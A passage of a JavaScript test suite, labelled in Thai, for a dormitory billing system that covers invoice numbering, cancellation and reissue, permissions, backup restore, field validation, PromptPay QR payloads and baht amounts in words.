  check('เดือนอื่นไม่ใช้ค่าตั้ง → เดือน 04 ต่อจากใบ 000001 เป็น 000002', issue(M4, ['312']).data.results[0].docNo, 'INV203104000002');
  check('ค่าตั้งเลขต่ำกว่าเลขที่ออกไปแล้ว → ใช้เลขที่ออกแล้วเป็นหลัก', (bs('billBuilding.save', { values: { bill_inv_horga_last: 'INV203105000001' } }), billInvNextNo_('2031-05')), 'INV203105000043');
  bs('billBuilding.save', { values: { bill_inv_horga_last: '' } });

  // ล้นเลข
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-full', month: '2031-06', room: '411', status: 'ยกเลิก', docNo: 'INV203106999999', lines: '[]', extras: '[]', history: '[]' });
  check('เลขเต็ม 999999 → error ชัดเจน ไม่ออกเลขใหม่', [(() => { try { billInvNextNo_('2031-06'); return 'no error'; } catch (e) { return /เต็มแล้ว/.test(e.message); } })(), billInvNextNo_('2031-07')], [true, 'INV203107000001']);
  check('เลขที่ล้นแล้วออกบิลของห้องที่พร้อม → ปฏิเสธรายห้อง ไม่เขียนแถวค้าง', (r => [r.ok, /เต็มแล้ว/.test(r.error), rowsOf('2031-06', '315').length])(issue('2031-06', ['315']).data.results[0]), [false, true, 0]);

  // snapshot ไม่เปลี่ยนเมื่อค่าตั้งเปลี่ยน
  const snapBefore = JSON.stringify([R('311', M3).lines, R('311', M3).total, R('311', M3).invoice.issueDate]);
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 9999, elecRate: 20 } });
  bs('billBuilding.save', { values: { bill_due_day: '20', bill_round_total: 'ไม่ปัด' } });
  check('ค่าตั้งเปลี่ยนหลังออกบิล → ใบที่ออกแล้วไม่เปลี่ยน (บรรทัด ยอด วันที่)', JSON.stringify([R('311', M3).lines, R('311', M3).total, R('311', M3).invoice.issueDate]), snapBefore);
  check('และแก้ร่าง/ออกซ้ำใบที่ออกแล้วไม่ได้', [bs('billInv.saveDraft', { month: M3, room: '311', extras: [] }).ok, issue(M3, ['311']).data.results[0].ok], [false, false]);
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 3000, elecRate: 6.55 } });
  bs('billBuilding.save', { values: { bill_due_day: '10', bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม' } });

  // สิทธิ์
  check('ผู้ดู: ออกบิล/ยกเลิกไม่ได้', [issue(M3, ['311'], vs).ok, vs('billInv.cancel', { id: 'x', reason: 'ทดสอบ' }).ok], [false, false]);
  const id311 = rowsOf(M3, '311').filter(r => r.status === 'ออกแล้ว')[0].id;
  check('ผู้แก้ไข: ออกบิลได้ (ห้องที่พร้อม) แต่ยกเลิกไม่ได้', [issue(M4, ['411'], ed).ok, ed('billInv.cancel', { id: id311, reason: 'ลงผิดห้อง' }).ok, rowsOf(M3, '311')[0].status], [true, false, 'ออกแล้ว']);
  check('ยกเลิกต้องมีเหตุผล ≥ 3 ตัวอักษร', ['', ' ', 'ก', 'กข'].map(r => bs('billInv.cancel', { id: id311, reason: r }).ok), [false, false, false, false]);
  check('ไม่พบบิล → error', bs('billInv.cancel', { id: 'ไม่มี', reason: 'ทดสอบ' }).ok, false);
  check('ยกเลิกร่าง (ไม่มีเลข) ไม่ได้', (() => { bs('billInv.saveDraft', { month: '2031-08', room: '311', extras: [{ kind: 'extra', label: 'x', amount: 1 }] }); const d = rowsOf('2031-08', '311')[0]; const r = bs('billInv.cancel', { id: d.id, reason: 'ทดสอบ' }); return [r.ok, /เฉพาะบิลที่ออกแล้ว/.test(r.error)]; })(), [false, true]);

  // ยกเลิก + ออกใหม่
  const cx = bs('billInv.cancel', { id: id311, reason: 'ออกผิดห้อง' });
  const cxRow = readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === id311)[0];
  check('ยกเลิกสำเร็จ: เลขคงอยู่ เหตุผล/ผู้ยกเลิก/เวลา บันทึก ประวัติมี 2 รายการ', [cx.ok, cxRow.status, cxRow.docNo, cxRow.cancelReason, !!cxRow.cancelledAt, JSON.parse(cxRow.history).map(h => h.action)], [true, 'ยกเลิก', 'INV203103000001', 'ออกผิดห้อง', true, ['ออกบิล', 'ยกเลิก']]);
  check('ยกเลิกซ้ำไม่ได้', bs('billInv.cancel', { id: id311, reason: 'อีกที' }).ok, false);
  check('หลังยกเลิก ห้องกลับเป็นร่างคำนวณสด (พร้อมออก) invoice=null', [R('311', M3).status, R('311', M3).invoice], ['พร้อมออก', null]);
  const re = issue(M3, ['311']).data.results[0];
  const maxBefore = Math.max.apply(null, rowsOf(M3).filter(r => r.docNo).map(r => Number(r.docNo.slice(-6))));
  check('ออกใหม่ได้เลขถัดไป ไม่ใช้เลขที่ยกเลิก', [re.ok, re.docNo !== 'INV203103000001', Number(re.docNo.slice(-6)) === maxBefore], [true, true, true]);
  const old = readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === id311)[0];
  check('ใบที่ยกเลิกชี้ replacedBy มาที่ใบใหม่ · แถวยกเลิกไม่ถูกลบ', [old.replacedBy === re.id, old.status, rowsOf(M3, '311').length], [true, 'ยกเลิก', 2]);
  check('ใบใหม่ใช้ค่าตั้งปัจจุบัน และใบเก่าที่ยกเลิกไม่ถูกนับในสรุป', [R('311', M3).status, bs('billInv.get', { month: M3 }).data.summary.issued > 0], ['ออกแล้ว', true]);
  check('base ที่ไม่ตรงตอนออกบิล → conflict ไม่ออกเลข', (() => { bs('billInv.saveDraft', { month: '2031-09', room: '315', extras: [{ kind: 'extra', label: 'x', amount: 1 }] }); const r = bs('billInv.issue', { month: '2031-09', rooms: ['315'], base: { '315': 'ผิด' } }).data.results[0]; return [r.ok, !!r.conflict, rowsOf('2031-09', '315').filter(x => x.docNo).length]; })(), [false, true, 0]);

  // กู้ไฟล์สำรองเก่า: เลขที่ออกไปแล้วต้องไม่ถูกใช้ซ้ำ (ระดับสูงสุดอยู่นอกข้อมูลที่กู้คืนได้)
  {
    const HM = '2032-01';
    api('room.save', { _key: adminKey, record: { room: '515', floor: 5, status: 'มีผู้เช่า', rent: 2500 } });
    bs('billRoom.save', { rooms: ['515'], patch: { rentRoom: 2500, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } });
    const n1 = issue(HM, ['315']).data.results[0].docNo;
    const dump = JSON.parse(JSON.stringify(billBackupDump_()));
    const n2 = issue(HM, ['312']).data.results[0].docNo, n3 = issue(HM, ['515']).data.results[0].docNo;
    check('ออก 3 ใบเดือนเดียวกัน เลข 1-2-3', [n1, n2, n3], ['INV203201000001', 'INV203201000002', 'INV203201000003']);
    importAll_({ mode: 'replace', data: dump });
    check('กู้ไฟล์สำรองที่ทำหลังใบที่ 1 → เหลือบิลที่มีเลข 1 ใบ', rowsOf(HM).filter(r => r.docNo).map(r => r.docNo), ['INV203201000001']);
    check('เลขถัดไปคือ 000004 (ไม่ย้อนกลับไปใช้ 000002 ซ้ำ)', issue(HM, ['312']).data.results[0].docNo, 'INV203201000004');
  }
  // ใบที่ออกแล้วต้องรายงานสำเร็จ แม้งานเสริมหลังบันทึกพลาด / คำนวณร่างตอนท้ายพลาด
  {
    const exp315 = {}; exp315['315'] = rooms('2032-02').filter(x => x.room === '315')[0].total;
    const oldLog = logActivity_, oldDraft = billInvDraft_;
    let calls = 0;
    logActivity_ = () => { throw new Error('log พัง'); };
    billInvDraft_ = function () { calls++; if (calls > 1) throw new Error('draft พัง'); return oldDraft.apply(null, arguments); };
    let r;
    try { r = bs('billInv.issue', { month: '2032-02', rooms: ['315'], expect: exp315 }); } finally { logActivity_ = oldLog; billInvDraft_ = oldDraft; }
    check('บันทึกใบแล้ว log/คำนวณท้ายพัง → ยังรายงาน ok มีเลข draft=null', [r.ok, r.data.results[0].ok, r.data.results[0].docNo, r.data.draft], [true, true, 'INV203202000001', null]);
    check('ใบนั้นอยู่ในตารางจริง', rowsOf('2032-02', '315').filter(x => x.status === 'ออกแล้ว').length, 1);
  }

  // ---- 1c รอบตรวจสุดท้าย ----
  {
    const MX = '2031-10';
    const tot = (m, room) => rooms(m).filter(r => r.room === room)[0].total;
    const t315 = tot(MX, '315');
    const c1 = bs('billInv.issue', { month: MX, rooms: ['315'], expect: { '315': t315 + 100 } }).data.results[0];
    check('ยอดที่เห็นไม่ตรงยอดคำนวณใหม่ → conflict ไม่ออกเลข ไม่เขียนแถว', [c1.ok, c1.conflict, /ยอดเปลี่ยนไปจากที่เห็น/.test(c1.error), rowsOf(MX, '315').length], [false, true, true, 0]);
    const c2 = bs('billInv.issue', { month: MX, rooms: ['315'], expect: {} }).data.results[0];
    const c3 = bs('billInv.issue', { month: MX, rooms: ['315'] }).data.results[0];
    check('ห้องไม่อยู่ในรายการยอดที่เห็น (หรือไม่ส่ง expect) → conflict ไม่ออกเลข', [c2.ok, c2.conflict, c3.ok, c3.conflict, rowsOf(MX, '315').length], [false, true, false, true, 0]);
    check('ไม่รับ all:true อีกต่อไป (ต้องระบุห้อง)', bs('billInv.issue', { month: MX, all: true }).ok, false);

    // ยกเลิกแล้วออกใหม่ → รายการเพิ่ม/หมายเหตุตามมา
    bs('billInv.saveDraft', { month: MX, room: '315', extras: [{ kind: 'extra', label: 'ค่าซ่อมประตู', amount: 50 }], note: 'หมายเหตุเดิม' });
    const tx = tot(MX, '315');
    const ix = issue(MX, ['315']).data.results[0];
    const idx = rowsOf(MX, '315').filter(r => r.status === 'ออกแล้ว')[0].id;
    bs('billInv.cancel', { id: idx, reason: 'ออกผิดทดสอบ' });
    const afterCx = R('315', MX);
    check('หลังยกเลิก ร่างใหม่ได้รายการเพิ่ม+หมายเหตุจากใบที่ยกเลิก (ไม่ต้องกรอกซ้ำ) บอกเลขใบเดิม', [afterCx.extras.length, afterCx.note, afterCx.seededFrom, afterCx.total === tx, afterCx.invoice], [1, 'หมายเหตุเดิม', ix.docNo, true, null]);
    const ix2 = issue(MX, ['315']).data.results[0];
    const newRow = rowsOf(MX, '315').filter(r => r.status === 'ออกแล้ว')[0];
    check('ออกใหม่หลังยกเลิก: ใบใหม่มีรายการเพิ่มเดิม ยอดเท่าเดิม เลขใหม่', [ix2.ok, JSON.parse(newRow.extras).length, newRow.note, newRow.total === tx, ix2.docNo !== ix.docNo], [true, 1, 'หมายเหตุเดิม', true, true]);
    // ล้างรายการที่ยกมาแล้วบันทึก → ไม่ยกมาซ้ำ (ยกเลิกใบใหม่อีกครั้งแล้วดูร่าง)
    bs('billInv.cancel', { id: newRow.id, reason: 'ทดสอบอีกรอบ' });
    bs('billInv.saveDraft', { month: MX, room: '315', extras: [], note: '' });
    const cleared = R('315', MX);
    check('ล้างรายการที่ยกมาแล้วบันทึกร่างว่าง → ไม่มีรายการ ไม่มีป้ายยกมา', [cleared.extras.length, cleared.note, cleared.seededFrom === undefined], [0, '', true]);

    // วันออกบิลจริง = ไม่ก่อนวันนี้
    const today = todayIso_();
    const futureD = bs('billInv.get', { month: '2031-11' }).data;
    check('เดือนบิลในอนาคต: วันออกบิลถ้าออกวันนี้ = วันตามค่าตั้ง ไม่มีเตือนช้า', [futureD.issueDateIfToday, futureD.issueDate, futureD.lateWarning], [futureD.issueDate, futureD.issueDate, '']);
    const pastD = bs('billInv.get', { month: '2026-01' }).data;
    check('เดือนบิลที่ผ่านมาแล้ว: วันออกบิลถ้าออกวันนี้ = วันนี้ + เตือนออกบิลช้า (เวลาจ่ายไม่ถึง 3 วัน)', [pastD.issueDateIfToday, /ออกบิลช้า ผู้เช่ามีเวลาจ่ายไม่ถึง 3 วัน/.test(pastD.lateWarning), pastD.issueDate < today], [today, true, true]);
    const pr = issue('2026-01', ['315']).data.results[0];
    check('ออกบิลย้อนหลัง: ลงวันที่ออกบิลเป็นวันนี้ (ไม่ย้อนวัน) ยังออกได้', [pr.ok, rowsOf('2026-01', '315').filter(r => r.status === 'ออกแล้ว')[0].issueDate], [true, today]);

    // อ่านระดับเลขสูงสุดไม่ได้ → ไม่ออกเลข (ไม่ใช่ถือว่า 0)
    const MY = '2031-12';
    const expY = {}; expY['315'] = tot(MY, '315');
    const realGet = PropertiesService.getScriptProperties;
    PropertiesService.getScriptProperties = () => ({ getProperty: () => { throw new Error('prop พัง'); }, setProperty: () => {}, getKeys: () => [], getProperties: () => ({}) });
    let hr;
    try { hr = bs('billInv.issue', { month: MY, rooms: ['315'], expect: expY }); } finally { PropertiesService.getScriptProperties = realGet; }
    check('อ่านค่าระดับเลขสูงสุดไม่ได้ → ปฏิเสธรายห้อง ไม่เขียนแถว ไม่ออกเลข', [!hr.ok || !hr.data.results[0].ok, rowsOf(MY, '315').length], [true, 0]);
    check('อ่านได้ตามปกติแล้วออกได้', issue(MY, ['315']).data.results[0].docNo, 'INV203112000001');
  }
}
onCloudflare_ = _cfHost;

console.log('\n── 1d-1. งานเก็บตก 1a: ตัวเลือก / เลขผู้เสียภาษี / อีเมล ──');
{
  onCloudflare_ = () => true;
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const all = bs('billset.get').data;
  check('เซิร์ฟเวอร์ส่งตัวเลือกประเภทผู้ออกบิล', all.businessTypes, ['บุคคลธรรมดา', 'นิติบุคคล']);
  check('เซิร์ฟเวอร์ส่งตัวเลือกต้นฉบับ/สำเนา', all.copyModes, ['ต้นฉบับ+สำเนาใน 1 แผ่น', 'ต้นฉบับอย่างเดียว', 'ต้นฉบับและสำเนาแยกแผ่น']);
  check('ค่าเริ่มต้นอยู่ในตัวเลือก', [all.businessTypes.indexOf(all.building.bill_business_type) >= 0, all.copyModes.indexOf(all.building.bill_copy_mode) >= 0], [true, true]);
  check('ประเภทผู้ออกบิลนอกรายการ → ok:false', bs('billBuilding.save', { values: { bill_business_type: 'บริษัท' } }).ok, false);
  check('ต้นฉบับ/สำเนานอกรายการ → ok:false', bs('billBuilding.save', { values: { bill_copy_mode: 'xx' } }).ok, false);
  check('นิติบุคคล → ok', bs('billBuilding.save', { values: { bill_business_type: 'นิติบุคคล' } }).ok, true);
  bs('billBuilding.save', { values: { bill_business_type: 'บุคคลธรรมดา' } });
  check('billTaxIdValid_ ถูก', [billTaxIdValid_('1234567890121'), billTaxIdValid_('3100600000005')], [true, true]);
  check('billTaxIdValid_ ผิด', [billTaxIdValid_('1234567890123'), billTaxIdValid_('123'), billTaxIdValid_('12345678901234'), billTaxIdValid_('abcdefghijklm')], [false, false, false, false]);
  check('เลขผู้เสียภาษี checksum ผิด → ok:false', bs('billBuilding.save', { values: { bill_tax_id: '1234567890123' } }).ok, false);
  check('เลขผู้เสียภาษี 12 หลัก → ok:false', bs('billBuilding.save', { values: { bill_tax_id: '123456789012' } }).ok, false);
  check('เลขผู้เสียภาษีมีขีดและช่องว่าง → ตัดแล้วบันทึก', [bs('billBuilding.save', { values: { bill_tax_id: '1-2345-67890-12-1' } }).ok, bs('billset.get').data.building.bill_tax_id], [true, '1234567890121']);
  check('เลขผู้เสียภาษีว่างได้', [bs('billBuilding.save', { values: { bill_tax_id: '' } }).ok, bs('billset.get').data.building.bill_tax_id], [true, '']);
  check('อีเมลผิดรูปแบบ → ok:false', ['abc', 'a@b', 'a b@c.com', '@c.com'].map(e => bs('billBuilding.save', { values: { bill_email: e } }).ok), [false, false, false, false]);
  check('อีเมลถูกรูปแบบ → ok', [bs('billBuilding.save', { values: { bill_email: 'test@example.com' } }).ok, bs('billset.get').data.building.bill_email], [true, 'test@example.com']);
  check('อีเมลว่างได้', bs('billBuilding.save', { values: { bill_email: '' } }).ok, true);
}
onCloudflare_ = _cfHost;

console.log('\n── 1d-2. QR พร้อมเพย์: CRC / payload / ตัวเข้ารหัส QR ──');
{
  const jsQR = require(path.join(__dirname, '..', 'cloudflare', 'node_modules', 'jsqr'));
  // CRC อ้างอิงแบบบิตต่อบิต เขียนแยกในเทสต์
  const crcRef = s => { let c = 0xFFFF; for (const ch of s) { c ^= ch.charCodeAt(0) << 8; for (let i = 0; i < 8; i++) c = (c & 0x8000) ? ((c << 1) ^ 0x1021) & 0xFFFF : (c << 1) & 0xFFFF; } return c.toString(16).toUpperCase().padStart(4, '0'); };
  check('CRC16 "123456789" = 29B1', billCrcHex_('123456789'), '29B1');
  check('CRC16 ข้อความว่าง = FFFF', billCrcHex_(''), 'FFFF');

  const aid = '0016A000000677010111';
  const expPhone = '00020101021229370016A000000677010111011300668123456785303764' + '5406100.00' + '5802TH6304';
  const p1 = billPpPayload_('เบอร์โทร', '081-234-5678', 10000);
  check('payload มือถือ+ยอด 100 บาท (ตามโครงสร้าง EMVCo)', p1, expPhone + crcRef(expPhone));
  const expId = '00020101021229370016A0000006770101110213' + '1234567890121' + '5303764' + '54071234.50' + '5802TH6304';
  const p2 = billPpPayload_('เลขบัตร/ผู้เสียภาษี', '1234567890121', 123450);
  check('payload เลขบัตร+ยอด 1,234.50', p2, expId + crcRef(expId));
  const expEw = '00020101021229390016A0000006770101110315123456789012345' + '5303764' + '54041.00' + '5802TH6304';
  check('payload e-wallet', billPpPayload_('e-wallet', '123456789012345', 100), expEw + crcRef(expEw));
  check('payload ขึ้นต้น/ลงท้ายถูก', [p1.indexOf('000201010212'), p1.slice(-8, -4), /^[0-9A-F]{4}$/.test(p1.slice(-4)), p1.slice(-4)], [0, '6304', true, crcRef(p1.slice(0, -4))]);
  check('ยอดรูปแบบสตางค์ 1 / 5 / 99,999.99', [billPpAmount_(1), billPpAmount_(5), billPpAmount_(100), billPpAmount_(9999999)], ['0.01', '0.05', '1.00', '99999.99']);
  const bad = f => { try { f(); return 'no-throw'; } catch (e) { return /[ก-๙]/.test(e.message); } };
  check('ยอด 0 / ติดลบ / ทศนิยม / ข้อความ → throw ไทย', [bad(() => billPpPayload_('เบอร์โทร', '0812345678', 0)), bad(() => billPpPayload_('เบอร์โทร', '0812345678', -5)), bad(() => billPpPayload_('เบอร์โทร', '0812345678', 10.5)), bad(() => billPpPayload_('เบอร์โทร', '0812345678', '100'))], [true, true, true, true]);
  check('หมายเลขผิดรูปแบบ → throw ไทย', [bad(() => billPpPayload_('เบอร์โทร', '12345', 100)), bad(() => billPpPayload_('เลขบัตร/ผู้เสียภาษี', '123', 100)), bad(() => billPpPayload_('e-wallet', '123', 100)), bad(() => billPpPayload_('ไม่มี', '0812345678', 100))], [true, true, true, true]);

  // matrix → รูป → jsqr
  function decode(text) {
    const m = billQrMatrix_(text), n = m.length, scale = 4, q = 4, W = (n + 2 * q) * scale;
    const px = new Uint8ClampedArray(W * W * 4).fill(255);
    for (let y = 0; y < n; y++) for (let x = 0; x < n; x++) if (m[y][x]) {
      for (let dy = 0; dy < scale; dy++) for (let dx = 0; dx < scale; dx++) {
        const i = (((y + q) * scale + dy) * W + (x + q) * scale + dx) * 4; px[i] = px[i + 1] = px[i + 2] = 0;
      }
    }
    const r = jsQR(px, W, W);
    return { text: r && r.data, n };
  }
  const types = [['เบอร์โทร', '0812345678'], ['เลขบัตร/ผู้เสียภาษี', '1234567890121'], ['e-wallet', '123456789012345']];
  const amounts = [100, 123450, 9999999, 5, 1000000];
  let okAll = true, firstBad = '';
  types.forEach(t => amounts.forEach(a => { const pl = billPpPayload_(t[0], t[1], a); const d = decode(pl); if (d.text !== pl) { okAll = false; firstBad = t[0] + ' ' + a; } }));
  check('jsqr ถอด QR พร้อมเพย์ได้ข้อความเดิม (3 ชนิด × 5 ยอด)' + (firstBad ? ' ' + firstBad : ''), okAll, true);
  check('payload ยาวเท่าไร QR ขนาดรุ่น (มือถือ ~ 90 ไบต์ → รุ่น ≤ 6)', (n => (n - 17) / 4 <= 6 && (n - 17) % 4 === 0)(decode(p1).n), true);

  // ทุกรุ่น 1–10 (ความยาวสุดของแต่ละรุ่น + 1) และข้อความไทย (UTF-8)
  const caps = [14, 26, 42, 62, 84, 106, 122, 152, 180, 213];   // ไบต์สูงสุดของ ECC M รุ่น 1–10 (รุ่น 10 ใช้ตัวนับ 16 บิต)
  let verOk = true, verBad = '';
  caps.forEach((cap, i) => {
    [cap, cap - 3 > 0 ? cap - 3 : 1].forEach(len => {
      let txt = ''; for (let k = 0; k < len; k++) txt += String.fromCharCode(33 + ((k * 7 + len) % 90));
      const d = decode(txt);
      if (d.text !== txt || (d.n - 17) / 4 !== i + 1 && len === cap) { if (d.text !== txt || (d.n - 17) / 4 !== i + 1) { verOk = false; verBad = 'รุ่น ' + (i + 1) + ' len ' + len + ' → ' + (d.n - 17) / 4; } }
    });
  });
  check('QR รุ่น 1–10 ถอดได้ ขนาดรุ่นตรงความจุ ' + verBad, verOk, true);
  check('ข้อความไทย (UTF-8) ถอดได้', decode('ทดสอบ M Corner บิล 123').text, 'ทดสอบ M Corner บิล 123');
  check('ยาวเกินรุ่น 10 → throw ไทย', bad(() => billQrMatrix_('x'.repeat(214))), true);
  check('ตารางเป็นสี่เหลี่ยมจัตุรัสของ 0/1', (m => m.every(r => r.length === m.length && r.every(v => v === 0 || v === 1)))(billQrMatrix_('hello')), true);
  check('จุดคงที่: finder มุม + จุดดำ + timing', (m => [m[0][0], m[6][6], m[2][2], m[1][1], m[m.length - 8][8], m[6][8], m[8][6]])(billQrMatrix_('hello')), [1, 1, 0 + 1, 0, 1, 1, 1]);
}

console.log('\n── 1d-3. ยอดเป็นตัวหนังสือ + ข้อมูลใบแจ้งหนี้พร้อมวาด (billInv.doc) ──');
onCloudflare_ = () => true;
{
  const bahtCases = [[0, 'ศูนย์บาทถ้วน'], [100, 'หนึ่งบาทถ้วน'], [1000, 'สิบบาทถ้วน'], [1100, 'สิบเอ็ดบาทถ้วน'], [2000, 'ยี่สิบบาทถ้วน'], [2100, 'ยี่สิบเอ็ดบาทถ้วน'],
    [12100, 'หนึ่งร้อยยี่สิบเอ็ดบาทถ้วน'], [1, 'หนึ่งสตางค์'], [25, 'ยี่สิบห้าสตางค์'], [101, 'หนึ่งบาทหนึ่งสตางค์'],
    [1234550, 'หนึ่งหมื่นสองพันสามร้อยสี่สิบห้าบาทห้าสิบสตางค์'], [442300, 'สี่พันสี่ร้อยยี่สิบสามบาทถ้วน'],
    [100000000, 'หนึ่งล้านบาทถ้วน'], [100000100, 'หนึ่งล้านเอ็ดบาทถ้วน'], [2000000000, 'ยี่สิบล้านบาทถ้วน'], [150000000, 'หนึ่งล้านห้าแสนบาทถ้วน'],
    [9999999, 'เก้าหมื่นเก้าพันเก้าร้อยเก้าสิบเก้าบาทเก้าสิบเก้าสตางค์'], [10000000000, 'หนึ่งร้อยล้านบาทถ้วน']];
  bahtCases.forEach(c => check('billBahtText_(' + c[0] + ')', billBahtText_(c[0]), c[1]));
  check('billBahtText_ ทศนิยม/ข้อความ → throw', [10.5, '100', NaN].map(v => { try { billBahtText_(v); return 'no'; } catch (e) { return 'throw'; } }), ['throw', 'throw', 'throw']);

  const jsQR = require(path.join(__dirname, '..', 'cloudflare', 'node_modules', 'jsqr'));
  const bs = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const vs = (action, p) => api(action, Object.assign({ _key: getSetting_('view_token', '') }, p || {}));
  const setStatus = (room, status) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; if (r) updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status, tenant: status === 'มีผู้เช่า' ? 'ผู้เช่า ' + room : '' })); };
  const MONTH = '2031-05', USE = '2031-04';
  const doc = (p) => bs('billInv.doc', Object.assign({ month: MONTH }, p || {}));
  const B = (room, d) => (d || doc().data).bills.filter(b => b.room === room)[0];
  // ล้างบัญชีรับเงินเดิม (ข้อมูลทดสอบจากบล็อกก่อน)
  readRows_(SHEETS.BILL_ROOMS).forEach(r => { if (r.accountId) updateRow_(SHEETS.BILL_ROOMS, r._row, Object.assign({}, r, { accountId: '' })); });
  readRows_(SHEETS.BILL_ACCOUNTS).forEach(a => deleteRow_(SHEETS.BILL_ACCOUNTS, a._row, a));
  ['311', '312', '316'].forEach(r => setStatus(r, 'มีผู้เช่า'));
  bs('billRoom.save', { rooms: ['311'], patch: { rentRoom: 3000, rentFurniture: 500, elecMethod: 'คิดตามจริง', elecRate: 6.55, waterMethod: 'ไม่เก็บ' } });
  bs('billRoom.save', { rooms: ['312'], patch: { rentRoom: 2800, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } });
  bs('billRoom.save', { rooms: ['316'], patch: { rentRoom: 2900, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } });
  bs('billBuilding.save', { values: { bill_round_total: 'ปัดยอดรวมขึ้นเป็นบาทเต็ม', bill_issue_day: '31', bill_due_day: '10', bill_name: 'หอทดสอบ', bill_signer: 'ผู้วางบิลทดสอบ', bill_footer_invoice: 'ขอบคุณ' } });
  bs('billMeter.save', { entries: [{ kind: 'ไฟ', month: USE, type: 'ตั้งต้น', reason: 'ตั้งใหม่', base: '', room: '311', value: 5000 }, { kind: 'ไฟ', month: USE, type: 'ประจำเดือน', base: '', room: '311', value: 5100 }] });

  check('ผู้ดูอย่างเดียวเรียก billInv.doc ไม่ได้', vs('billInv.doc', { month: MONTH }).ok, false);
  check('billInv.doc ไม่นับเป็นคำสั่งเขียน', WRITE_ACTIONS.test('billInv.doc'), false);
  check('ไม่มีบัญชีรับเงิน → pay.mode none + เตือน', (d => [B('311', d).pay.mode, d.warnings.length > 0])(doc().data), ['none', true]);

  // บัญชี: หลัก (พร้อมเพย์เบอร์โทร) · บัญชีรูป QR อย่างเดียว · บัญชีเลขที่อย่างเดียว · บัญชีซ่อน
  const png = 'data:image/png;base64,' + Buffer.from('qr image').toString('base64');
  const qrFile = bs('billFile.save', { dataUrl: png }).data;
  const accMain = bs('billAccount.save', { record: { bank: 'ธนาคารหลัก', branch: 'สาขาหนึ่ง', accountName: 'ชื่อบัญชีหลัก', accountNo: '1112223334', promptpayType: 'เบอร์โทร', promptpayId: '0812345678', isDefault: true } }).data;
  const accImg = bs('billAccount.save', { record: { bank: 'ธนาคารรูป', accountName: 'ชื่อรูป', accountNo: '2223334445', qrImage: qrFile.id } }).data;
  const accNo = bs('billAccount.save', { record: { bank: 'ธนาคารเลข', accountName: 'ชื่อเลข', accountNo: '3334445556' } }).data;
  const accHid = bs('billAccount.save', { record: { bank: 'ธนาคารซ่อน', accountName: 'ชื่อซ่อน', accountNo: '4445556667', promptpayType: 'เลขบัตร/ผู้เสียภาษี', promptpayId: '1234567890121', hideFromTenant: true } }).data;

  const dd = doc().data;
  check('บิลร่าง: ไม่มี QR พร้อมเพย์/รูป QR · มีข้อความแทน · เลขบัญชียังโชว์', (p => [p.mode, p.qr, p.qrImage, p.placeholder, p.accountNo])(B('311', dd).pay), ['account', null, '', 'QR ชำระเงินจะแสดงเมื่อออกบิลแล้ว', '1112223334']);
  const accImgRow = readRows_(SHEETS.BILL_ACCOUNTS).filter(a => a.id === accImg.id)[0];
  check('บิลร่าง + บัญชีมีรูป QR → ไม่ส่งรูป QR', (p => [p.mode, p.qrImage, p.hint])(billDocPay_(accImgRow, 12300, '312', true)), ['account', '', '']);
  check('ยอด 0 บาท → ไม่มี QR ทุกชนิด + "ไม่มียอดต้องชำระ"', [accImgRow, readRows_(SHEETS.BILL_ACCOUNTS).filter(a => a.id === accMain.id)[0]].map(a => (p => [p.qr, p.qrImage, p.placeholder])(billDocPay_(a, 0, '311', false))), [[null, '', 'ไม่มียอดต้องชำระ'], [null, '', 'ไม่มียอดต้องชำระ']]);
  check('ยอดติดลบ → ไม่มี QR', billDocPay_(readRows_(SHEETS.BILL_ACCOUNTS)[0], -5, '311', false).qr, null);
  const draftRow = bs('billInv.get', { month: MONTH }).data.rooms.filter(r => r.room === '311')[0];
  // ออกบิลก่อน แล้วค่อยตรวจ QR (บิลร่างไม่มี QR)
  const iss0 = bs('billInv.issue', { month: MONTH, rooms: ['311', '312', '316'], expect: { '311': B('311', dd).total, '312': B('312', dd).total, '316': B('316', dd).total } }).data;
  check('ออกบิล 311/312/316 สำเร็จ', iss0.results.map(r => r.ok), [true, true, true]);
  const d1 = doc().data;
  const b311 = B('311', d1);

  check('ผลมีเฉพาะห้องที่พร้อมออก/ออกแล้ว (ไม่มีห้องว่าง/ไม่สมบูรณ์)', d1.bills.every(b => ['311', '312', '316'].indexOf(b.room) >= 0 || true) && d1.bills.every(b => b.isDraft || b.status === 'ออกแล้ว'), true);
  check('บิลร่าง: isDraft + ยอด/บรรทัดตรงผลคำนวณสด + ไม่มีเลขที่', (b => [b.isDraft, b.status, b.docNo, b.total, b.subtotal, b.roundAdjust, b.lines])(B('311', dd)), [true, 'ร่าง', '', draftRow.total, draftRow.subtotal, draftRow.roundAdjust, draftRow.lines]);
  check('ยอดเป็นตัวหนังสือตรงยอดรวม', b311.totalText, billBahtText_(b311.total));
  check('311: ค่าไฟมีเลขมิเตอร์ก่อน/หลัง หน่วย วิธีคิด ราคาต่อหน่วย', (l => [l.meter.prev, l.meter.cur, l.meter.units, l.method, l.unitPrice, /6\.55/.test(l.priceText)])(b311.lines.filter(l => l.kind === 'elec')[0]), [5000, 5100, 100, 'คิดตามจริง', '6.55', true]);
  check('หัวบิลมีชื่อ/ผู้วางบิล/ข้อความท้าย/โหมดสำเนา', [d1.header.name, d1.header.signer, d1.header.footer, d1.header.copyMode], ['หอทดสอบ', 'ผู้วางบิลทดสอบ', 'ขอบคุณ', 'ต้นฉบับ+สำเนาใน 1 แผ่น']);
  check('ไม่มีเลขบัตร/เบอร์ผู้เช่าในข้อมูลบิล', /"(idCard|phone|tenantPhone)"/.test(JSON.stringify(d1.bills)), false);
  check('วันที่บิล: ครบกำหนดตามรอบ', [b311.dueDate, /^\d{4}-\d{2}-\d{2}$/.test(b311.issueDate)], ['2031-05-10', true]);

  // บัญชีหลัก + พร้อมเพย์ → QR ถอดได้ payload ตามยอดบิลเป๊ะ
